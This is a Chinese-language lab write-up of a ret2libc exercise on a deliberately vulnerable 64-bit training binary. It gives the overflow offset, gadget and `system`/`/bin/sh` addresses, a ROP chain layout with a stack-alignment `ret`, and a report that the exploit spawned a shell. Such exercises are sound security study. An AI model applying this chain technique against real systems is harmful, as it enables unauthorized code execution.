# ret2libc1 验证记录（x86-64）

## 目标程序

- ELF64，关闭 PIE，NX 开启，无 canary，Partial RELRO。
- 编译：gcc 4.8.5 `-O0 -fno-stack-protector -fno-pie`。
- `main`：`char s[0x60]`，`gets(s)`；程序内直接引用 `system`（在 PLT 中），且 `.data` 中有 `"/bin/sh"` 字符串。

## 64 位适配

32 位课堂版 payload 为 `padding + system_plt + 返回地址 + /bin/sh 地址`，参数经栈传递（`[esp+4]`）。64 位下参数放寄存器（SysV ABI：第一个参数在 `rdi`），需要 `pop rdi; ret` gadget；同时 `system` 入口要求 `rsp ≡ 8 (mod 16)`，因此链中插入一个裸 `ret` 做栈对齐。

## 地址与 payload

| 项 | 地址 |
| --- | --- |
| 返回地址偏移 | `0x60 + 8 = 0x68` |
| `system`（PLT） | `0x400480` |
| `/bin/sh`（.data） | `0x60103c` |
| `pop rdi; ret` | `0x4005e9` |
| 对齐 `ret` | `0x400288` |

```text
padding(0x68)
+ pop rdi; ret
+ /bin/sh 地址
+ ret                # 栈对齐
+ system
+ 0                  # system 返回后的地址（无实际意义）
```

偏移 0x68 处为返回地址槽；链中 `ret` 使 `system` 入口 `rsp ≡ 8 (mod 16)`，满足调用约定，避免 glibc 2.17 `system` 内 `movaps` 对齐崩溃。

## 运行与验证（2026-12-04，本机）

```bash
make -C src/ret2libc1 clean all
.venv/bin/python src/ret2libc1/exploit.py src/ret2libc1/target
```

连跑多次均取得 shell，`id` 输出 `uid=636598(yuxin21)`。